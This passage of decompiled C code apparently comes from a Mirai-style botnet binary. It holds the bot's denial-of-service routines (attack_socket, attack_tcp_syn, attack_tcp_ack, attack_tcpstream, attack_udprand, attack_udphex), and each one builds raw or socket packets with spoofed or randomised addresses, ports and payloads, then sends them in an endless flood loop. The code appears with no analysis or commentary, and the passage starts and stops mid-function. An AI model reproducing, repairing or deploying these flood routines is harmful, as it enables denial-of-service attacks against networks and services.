          __buf = *(void **)((int)pvVar1 + local_78[0] * 4);
          iVar4 = param_2 + local_78[0] * 0x18;
          if (*(byte *)(iVar4 + 0x14) < 0x20) {
            iVar4 = *(int *)(iVar4 + 0x10);
            uVar5 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar5 >> (*(byte *)(param_2 + local_78[0] * 0x18 + 0x14) & 0x3f)) + iVar4;
          }
          if (iVar3 == -1) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar6;
          }
          if (uVar8 == 0xffff) {
            sVar9 = rand_next();
            *(short *)((int)__buf + 4) = sVar9;
            *(short *)((int)__buf + 0x1c) = 999 - sVar9;
          }
          if ((bool)(bVar17 >> 1 & 1)) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar11;
          }
          if ((bool)(bVar16 >> 1 & 1)) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar11;
          }
          if (cVar15 == '\0') {
            uVar6 = rand_next();
          }
          else {
            uVar6 = *(undefined4 *)((int)__buf + 0x10);
          }
          *(undefined4 *)((int)__buf + 0x28) = uVar6;
          if (cVar14 != '\0') {
            rand_str((int)__buf + 0x34,iVar2);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar11 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x22) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar11;
          uVar11 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x32) = 0;
          *(undefined2 *)((int)__buf + 0x22) = uVar11;
          uVar11 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                   *(undefined2 *)((int)__buf + 0x30),iVar2 + 8);
          *(undefined2 *)((int)__buf + 0x32) = uVar11;
          __addr = (sockaddr *)(param_2 + local_78[0] * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_78[0] * 0x18) = 0x20000;
          sendto(__fd,__buf,iVar2 + 0x34,0x4000,__addr,0x10);
          local_78[0] = local_78[0] + 1;
        }
      } while( true );
    }
    close(__fd);
  }
  _restgpr_14_x();
  return;
}

// ---- attack_socket @ 10001dc8 ----

void attack_socket(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined2 uVar7;
  void *__s;
  uint uVar2;
  uint uVar3;
  int *piVar4;
  int iVar5;
  ssize_t sVar6;
  sockaddr *psVar9;
  ulonglong uVar8;
  uint *puVar10;
  longlong lVar11;
  uint local_2fe8 [3000];
  int aiStack_108 [32];
  sockaddr local_88;
  undefined4 local_78;
  undefined4 local_74;
  undefined4 local_70;
  undefined4 local_6c;
  socklen_t local_68;
  int local_64 [3];
  undefined4 *local_58;
  socklen_t *local_54;
  size_t local_50;
  
  uVar1 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  __s = malloc(uVar1 & 0xffff);
  local_88.sa_family = 2;
  local_88.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
  local_88.sa_data._0_2_ = uVar7;
  memset(__s,0,uVar1 & 0xffff);
  lVar11 = 1000;
  puVar10 = local_2fe8;
  do {
    *puVar10 = 0xffffffff;
    puVar10[1] = 0;
    puVar10[2] = 0;
    puVar10 = puVar10 + 3;
    lVar11 = lVar11 + -1;
  } while (lVar11 != 0);
  local_58 = &local_78;
  local_54 = &local_68;
  do {
    local_64[0] = 0;
    local_68 = 4;
    lVar11 = 1000;
    puVar10 = local_2fe8;
    do {
      uVar2 = puVar10[1];
      if (uVar2 == 1) {
        memset(aiStack_108,0,0x80);
        uVar2 = *puVar10;
        uVar8 = 0;
        local_70 = 0;
        local_6c = 10;
        aiStack_108[((int)uVar2 >> 5) + (uint)((int)uVar2 < 0 && (uVar2 & 0x1f) != 0)] =
             1 << (uVar2 & 0x1f);
        local_78 = 0;
        local_74 = 0;
        iVar5 = __select64(uVar2 + 1,0,aiStack_108,0,local_58);
        if (iVar5 == 1) {
          getsockopt(uVar2,1,4,local_64,local_54);
          if (local_64[0] == 0) {
            puVar10[1] = 2;
          }
          else {
LAB_10002020:
            close(uVar2);
            puVar10[1] = 0;
LAB_10001f70:
            puVar10[2] = 0;
          }
        }
        else {
          if (iVar5 == -1) {
            close(uVar2);
            puVar10[1] = 0;
            puVar10[2] = 0;
          }
          uVar3 = puVar10[2];
          iVar5 = __time64(0);
          if ((0 < iVar5) || ((iVar5 == 0 && ((ulonglong)(uVar3 + 5) < (uVar8 & 0xffffffff)))))
          goto LAB_10002020;
        }
      }
      else if (uVar2 == 2) {
        if ((uVar1 & 0xffff) == 1) {
          iVar5 = rand();
          uVar1 = iVar5 % 400 + 500;
        }
        local_50 = uVar1 & 0xffff;
        rand_str(__s,local_50);
        uVar2 = *puVar10;
        sVar6 = send(uVar2,__s,local_50,0x4000);
        if ((sVar6 == -1) && (piVar4 = __errno_location(), *piVar4 != 0xb)) goto LAB_10002020;
      }
      else if (uVar2 == 0) {
        uVar2 = socket(2,1,0);
        *puVar10 = uVar2;
        if (uVar2 != 0xffffffff) {
          uVar3 = fcntl64(uVar2,3,0);
          fcntl64(uVar2,4,uVar3 | 0x800);
          piVar4 = __errno_location();
          *piVar4 = 0;
          psVar9 = &local_88;
          iVar5 = connect(uVar2,&local_88,0x10);
          if ((iVar5 != -1) || (*piVar4 != 0x73)) {
            close(uVar2);
            goto LAB_10001f70;
          }
          puVar10[1] = 1;
          __time64(0);
          puVar10[2] = (uint)psVar9;
        }
      }
      lVar11 = lVar11 + -1;
      puVar10 = puVar10 + 3;
    } while (lVar11 != 0);
  } while( true );
}

// ---- attack_tcp_syn @ 100020ec ----

void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  void *__buf;
  void *pvVar1;
  undefined1 uVar18;
  short sVar8;
  undefined1 uVar19;
  char cVar20;
  short sVar9;
  short sVar10;
  uint uVar2;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  int iVar3;
  int __fd;
  int iVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined2 uVar16;
  undefined1 *puVar7;
  ushort uVar17;
  sockaddr *__addr;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte bVar21;
  byte in_cr3;
  byte bVar22;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  int local_78 [4];
  int local_68;
  undefined4 local_64;
  int local_60;
  uint local_4c;
  
  local_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar1 = calloc(param_1,4);
  uVar18 = attack_get_opt_int(param_3,param_4,2,0);
  sVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar19 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar20 = attack_get_opt_int(param_3,param_4,5,1);
  sVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar10 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_68 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_64 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar15 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar3 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_100be8a8);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_78[0] = 1;
    iVar4 = setsockopt(__fd,0,3,local_78,4);
    if (iVar4 != -1) {
      local_78[0] = 0;
      while( true ) {
        if ((int)param_1 <= local_78[0]) break;
        local_60 = local_78[0];
        puVar7 = (undefined1 *)calloc(0x80,1);
        puVar7[1] = uVar18;
        *(undefined1 **)((int)pvVar1 + local_60 * 4) = puVar7;
        *puVar7 = 0x45;
        *(undefined2 *)(puVar7 + 2) = 0x3c;
        *(short *)(puVar7 + 4) = sVar8;
        puVar7[8] = uVar19;
        if (cVar20 != '\0') {
          *(undefined2 *)(puVar7 + 6) = 0x4000;
        }
        puVar7[9] = 6;
        *(int *)(puVar7 + 0xc) = iVar3;
        *(short *)(puVar7 + 0x14) = sVar9;
        *(short *)(puVar7 + 0x16) = sVar10;
        *(undefined4 *)(puVar7 + 0x10) = *(undefined4 *)(param_2 + local_60 * 0x18 + 0x10);
        *(uint *)(puVar7 + 0x18) = uVar2 & 0xffff;
        *(ushort *)(puVar7 + 0x20) =
             (uVar11 & 1) << 5 | 0xa000 | (uVar12 & 1) << 4 | (uVar13 & 1) << 3 |
             ((ushort)local_64 & 1) << 2 | (uVar14 & 1) << 1 | uVar15 & 1 |
             *(ushort *)(puVar7 + 0x20) & 0xfc0;
        *(undefined2 *)(puVar7 + 0x28) = 0x204;
        uVar17 = rand_next();
        *(undefined4 *)(puVar7 + 0x2c) = 0x402080a;
        *(ushort *)(puVar7 + 0x2a) = (uVar17 & 0xf) + 0x578;
        uVar6 = rand_next();
        *(undefined4 *)(puVar7 + 0x34) = 0;
        *(undefined4 *)(puVar7 + 0x30) = uVar6;
        *(undefined4 *)(puVar7 + 0x38) = 0x1030306;
        local_78[0] = local_78[0] + 1;
      }
      bVar22 = (sVar9 == -1) << 1;
      bVar21 = (sVar10 == -1) << 1;
      do {
        for (local_78[0] = 0; local_78[0] < (int)param_1; local_78[0] = local_78[0] + 1) {
          __buf = *(void **)((int)pvVar1 + local_78[0] * 4);
          iVar4 = param_2 + local_78[0] * 0x18;
          if (*(byte *)(iVar4 + 0x14) < 0x20) {
            iVar4 = *(int *)(iVar4 + 0x10);
            uVar5 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar5 >> (*(byte *)(param_2 + local_78[0] * 0x18 + 0x14) & 0x3f)) + iVar4;
          }
          if (iVar3 == -1) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar6;
          }
          if (sVar8 == -1) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar16;
          }
          if ((bool)(bVar22 >> 1 & 1)) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar16;
          }
          if ((bool)(bVar21 >> 1 & 1)) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar16;
          }
          if (uVar2 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar6;
          }
          if (local_68 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar6;
          }
          if ((uVar11 & 0xff) != 0) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar16;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar16 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar16;
          uVar16 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x28,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar16;
          __addr = (sockaddr *)(param_2 + local_78[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  _restgpr_14_x();
  return;
}

// ---- attack_tcp_ack @ 10002584 ----

void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  void *__buf;
  void *pvVar2;
  undefined1 uVar18;
  short sVar10;
  undefined1 uVar19;
  char cVar20;
  short sVar11;
  short sVar12;
  uint uVar3;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  ushort uVar16;
  int iVar4;
  int iVar5;
  int __fd;
  int iVar6;
  uint uVar7;
  undefined4 uVar8;
  undefined2 uVar17;
  undefined1 *puVar9;
  sockaddr *__addr;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte bVar21;
  byte in_cr3;
  byte bVar22;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  int local_78 [4];
  int local_68;
  int local_64;
  undefined4 local_60;
  undefined4 local_5c;
  char local_58;
  int local_54;
  uint local_4c;
  
  local_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar2 = calloc(param_1,4);
  uVar18 = attack_get_opt_int(param_3,param_4,2,0);
  sVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar19 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar20 = attack_get_opt_int(param_3,param_4,5,0);
  sVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_68 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar15 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar16 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_64 = attack_get_opt_int(param_3,param_4,0xf,0);
  local_60 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar4 = attack_get_opt_int(param_3,param_4,0,0x200);
  local_5c = attack_get_opt_int(param_3,param_4,1,1);
  iVar5 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_100be8a8);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_78[0] = 1;
    iVar6 = setsockopt(__fd,0,3,local_78,4);
    if (iVar6 != -1) {
      local_58 = (char)uVar15;
      local_78[0] = 0;
      while( true ) {
        if ((int)param_1 <= local_78[0]) break;
        local_54 = local_78[0];
        puVar9 = (undefined1 *)calloc(0x5e6,1);
        puVar9[1] = uVar18;
        *(undefined1 **)((int)pvVar2 + local_54 * 4) = puVar9;
        *puVar9 = 0x45;
        *(short *)(puVar9 + 2) = (short)iVar4 + 0x28;
        *(short *)(puVar9 + 4) = sVar10;
        puVar9[8] = uVar19;
        if (cVar20 != '\0') {
          *(undefined2 *)(puVar9 + 6) = 0x4000;
        }
        puVar9[9] = 6;
        *(int *)(puVar9 + 0xc) = iVar5;
        *(short *)(puVar9 + 0x14) = sVar11;
        *(short *)(puVar9 + 0x16) = sVar12;
        *(undefined4 *)(puVar9 + 0x10) = *(undefined4 *)(param_2 + local_54 * 0x18 + 0x10);
        *(uint *)(puVar9 + 0x18) = uVar3 & 0xffff;
        *(ushort *)(puVar9 + 0x20) =
             (uVar13 & 1) << 5 | 0x5000 | (uVar14 & 1) << 4 | (uVar15 & 1) << 3 | (uVar16 & 1) << 2
             | (ushort)(local_64 << 1) & 2 | (ushort)local_60 & 1 |
             *(ushort *)(puVar9 + 0x20) & 0xfc0;
        uVar17 = rand_next();
        *(undefined2 *)(puVar9 + 0x22) = uVar17;
        if (local_58 != '\0') {
          *(ushort *)(puVar9 + 0x20) = *(ushort *)(puVar9 + 0x20) | 8;
        }
        rand_str(puVar9 + 0x28,iVar4);
        local_78[0] = local_78[0] + 1;
      }
      bVar1 = (char)local_5c != '\0';
      bVar22 = (sVar11 == -1) << 1;
      bVar21 = (sVar12 == -1) << 1;
      do {
        for (local_78[0] = 0; local_78[0] < (int)param_1; local_78[0] = local_78[0] + 1) {
          __buf = *(void **)((int)pvVar2 + local_78[0] * 4);
          iVar6 = param_2 + local_78[0] * 0x18;
          if (*(byte *)(iVar6 + 0x14) < 0x20) {
            iVar6 = *(int *)(iVar6 + 0x10);
            uVar7 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar7 >> (*(byte *)(param_2 + local_78[0] * 0x18 + 0x14) & 0x3f)) + iVar6;
          }
          if (iVar5 == -1) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar8;
          }
          if (sVar10 == -1) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar17;
          }
          if ((bool)(bVar22 >> 1 & 1)) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar17;
          }
          if ((bool)(bVar21 >> 1 & 1)) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar17;
          }
          if (uVar3 == 0xffff) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar8;
          }
          if (local_68 == 0xffff) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar8;
          }
          if (bVar1) {
            rand_str((int)__buf + 0x28,iVar4);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar17 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar17;
          uVar17 = checksum_tcpudp(__buf,(int)__buf + 0x14,iVar4 + 0x14U & 0xffff,iVar4 + 0x14U);
          *(undefined2 *)((int)__buf + 0x24) = uVar17;
          __addr = (sockaddr *)(param_2 + local_78[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar4 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  _restgpr_14_x();
  return;
}

// ---- attack_tcpstream @ 10002a4c ----

void attack_tcpstream(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  void *__buf;
  void *pvVar2;
  undefined1 uVar18;
  short sVar10;
  undefined1 uVar19;
  char cVar20;
  short sVar11;
  short sVar12;
  uint uVar3;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  ushort uVar16;
  int iVar4;
  int iVar5;
  int __fd;
  int iVar6;
  uint uVar7;
  undefined4 uVar8;
  undefined2 uVar17;
  undefined1 *puVar9;
  sockaddr *__addr;
  byte in_cr0;
  byte in_cr1;
  byte bVar21;
  byte in_cr2;
  byte bVar22;
  byte in_cr3;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  int aiStack_78 [4];
  int iStack_68;
  int iStack_64;
  undefined4 uStack_60;
  undefined4 uStack_5c;
  char cStack_58;
  int iStack_54;
  uint uStack_4c;
  
  uStack_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
              (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
              (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
              | (uint)(in_cr7 & 0xf);
  pvVar2 = calloc(param_1,4);
  uVar18 = attack_get_opt_int(param_3,param_4,2,0);
  sVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar19 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar20 = attack_get_opt_int(param_3,param_4,5,0);
  sVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iStack_68 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar15 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar16 = attack_get_opt_int(param_3,param_4,0xe,0);
  iStack_64 = attack_get_opt_int(param_3,param_4,0xf,0);
  uStack_60 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar4 = attack_get_opt_int(param_3,param_4,0,0x200);
  uStack_5c = attack_get_opt_int(param_3,param_4,1,1);
  iVar5 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_100be8a8);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    aiStack_78[0] = 1;
    iVar6 = setsockopt(__fd,0,3,aiStack_78,4);
    if (iVar6 != -1) {
      cStack_58 = (char)uVar15;
      aiStack_78[0] = 0;
      while( true ) {
        if ((int)param_1 <= aiStack_78[0]) break;
        iStack_54 = aiStack_78[0];
        puVar9 = (undefined1 *)calloc(0x5e6,1);
        puVar9[1] = uVar18;
        *(undefined1 **)((int)pvVar2 + iStack_54 * 4) = puVar9;
        *puVar9 = 0x45;
        *(short *)(puVar9 + 2) = (short)iVar4 + 0x28;
        *(short *)(puVar9 + 4) = sVar10;
        puVar9[8] = uVar19;
        if (cVar20 != '\0') {
          *(undefined2 *)(puVar9 + 6) = 0x4000;
        }
        puVar9[9] = 6;
        *(int *)(puVar9 + 0xc) = iVar5;
        *(short *)(puVar9 + 0x14) = sVar11;
        *(short *)(puVar9 + 0x16) = sVar12;
        *(undefined4 *)(puVar9 + 0x10) = *(undefined4 *)(param_2 + iStack_54 * 0x18 + 0x10);
        *(uint *)(puVar9 + 0x18) = uVar3 & 0xffff;
        *(ushort *)(puVar9 + 0x20) =
             (uVar13 & 1) << 5 | 0x5000 | (uVar14 & 1) << 4 | (uVar15 & 1) << 3 | (uVar16 & 1) << 2
             | (ushort)(iStack_64 << 1) & 2 | (ushort)uStack_60 & 1 |
             *(ushort *)(puVar9 + 0x20) & 0xfc0;
        uVar17 = rand_next();
        *(undefined2 *)(puVar9 + 0x22) = uVar17;
        if (cStack_58 != '\0') {
          *(ushort *)(puVar9 + 0x20) = *(ushort *)(puVar9 + 0x20) | 8;
        }
        rand_str(puVar9 + 0x28,iVar4);
        aiStack_78[0] = aiStack_78[0] + 1;
      }
      bVar1 = (char)uStack_5c != '\0';
      bVar22 = (sVar11 == -1) << 1;
      bVar21 = (sVar12 == -1) << 1;
      do {
        for (aiStack_78[0] = 0; aiStack_78[0] < (int)param_1; aiStack_78[0] = aiStack_78[0] + 1) {
          __buf = *(void **)((int)pvVar2 + aiStack_78[0] * 4);
          iVar6 = param_2 + aiStack_78[0] * 0x18;
          if (*(byte *)(iVar6 + 0x14) < 0x20) {
            iVar6 = *(int *)(iVar6 + 0x10);
            uVar7 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar7 >> (*(byte *)(param_2 + aiStack_78[0] * 0x18 + 0x14) & 0x3f)) + iVar6;
          }
          if (iVar5 == -1) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar8;
          }
          if (sVar10 == -1) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar17;
          }
          if ((bool)(bVar22 >> 1 & 1)) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar17;
          }
          if ((bool)(bVar21 >> 1 & 1)) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar17;
          }
          if (uVar3 == 0xffff) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar8;
          }
          if (iStack_68 == 0xffff) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar8;
          }
          if (bVar1) {
            rand_str((int)__buf + 0x28,iVar4);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar17 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar17;
          uVar17 = checksum_tcpudp(__buf,(int)__buf + 0x14,iVar4 + 0x14U & 0xffff,iVar4 + 0x14U);
          *(undefined2 *)((int)__buf + 0x24) = uVar17;
          __addr = (sockaddr *)(param_2 + aiStack_78[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar4 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  _restgpr_14_x();
  return;
}

// ---- attack_udprand @ 10002a50 ----

void attack_udprand(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  void *pvVar2;
  short sVar5;
  short sVar6;
  uint uVar3;
  char cVar8;
  undefined *__buf;
  short sVar7;
  int __fd;
  uint uVar4;
  int iVar9;
  size_t sVar10;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte in_cr3;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  sockaddr local_48;
  uint local_38;
  
  local_38 = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar2 = calloc(param_1,4);
  sVar5 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,0,0x400);
  cVar8 = attack_get_opt_int(param_3,param_4,1,1);
  memset(&local_48,0,0x10);
  if (sVar6 == -1) {
    sVar6 = rand_next();
  }
  iVar9 = 0;
  while( true ) {
    if ((int)param_1 <= iVar9) {
      if (cVar8 == '\0') {
        uVar3 = 0x32;
        __buf = PTR_DAT_100be8ac;
      }
      else {
        __buf = (undefined *)malloc((uVar3 & 0xffff) + 1);
        rand_str(__buf,uVar3 & 0xffff);
      }
      do {
        for (sVar10 = 0; param_1 != sVar10; sVar10 = sVar10 + 1) {
          send(*(int *)((int)pvVar2 + sVar10 * 4),__buf,uVar3 & 0xffff,0x4000);
        }
      } while( true );
    }
    sVar7 = sVar5;
    if (sVar5 == -1) {
      sVar7 = rand_next();
    }
    *(short *)param_2->sa_data = sVar7;
    __fd = socket(2,2,0);
    *(int *)((int)pvVar2 + iVar9 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    local_48.sa_family = 2;
    local_48.sa_data._0_2_ = sVar6;
    bind(__fd,&local_48,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      iVar1 = *(int *)(param_2 + 1);
      uVar4 = rand_next();
      *(uint *)(param_2->sa_data + 2) = (uVar4 >> ((byte)param_2[1].sa_data[2] & 0x3f)) + iVar1;
    }
    iVar9 = iVar9 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  _restgpr_19_x();
  return;
}

// ---- attack_udphex @ 10002c50 ----

void attack_udphex(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  void *pvVar2;
  void *pvVar3;
  short sVar7;
  short sVar8;
  uint uVar4;
  char cVar10;
  void *pvVar5;
  short sVar9;
  int __fd;
  uint uVar6;
  int iVar11;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte in_cr3;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  sockaddr local_58;
  uint local_40;
  
  local_40 = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar2 = calloc(param_1,4);
  pvVar3 = calloc(param_1,4);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar10 = attack_get_opt_int(param_3,param_4,1,1);
  memset(&local_58,0,0x10);
  if (sVar8 == -1) {
    sVar8 = rand_next();
  }
  iVar11 = 0;
  while( true ) {
    if ((int)param_1 <= iVar11) {
      do {
        for (iVar11 = 0; iVar11 != param_1 << 2; iVar11 = iVar11 + 4) {
          pvVar5 = *(void **)((int)pvVar2 + iVar11);
          if (cVar10 != '\0') {
            rand_str(pvVar5,uVar4 & 0xffff);
          }
          send(*(int *)((int)pvVar3 + iVar11),pvVar5,uVar4 & 0xffff,0x4000);
        }
      } while( true );
    }
    rand();
    pvVar5 = calloc(0xffff,1);
    *(void **)((int)pvVar2 + iVar11 * 4) = pvVar5;
    sVar9 = sVar7;
    if (sVar7 == -1) {
      sVar9 = rand_next();
    }
    *(short *)param_2->sa_data = sVar9;
    __fd = socket(2,2,0);
    *(int *)((int)pvVar3 + iVar11 * 4) = __fd;
    if (__fd == -1) break;
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
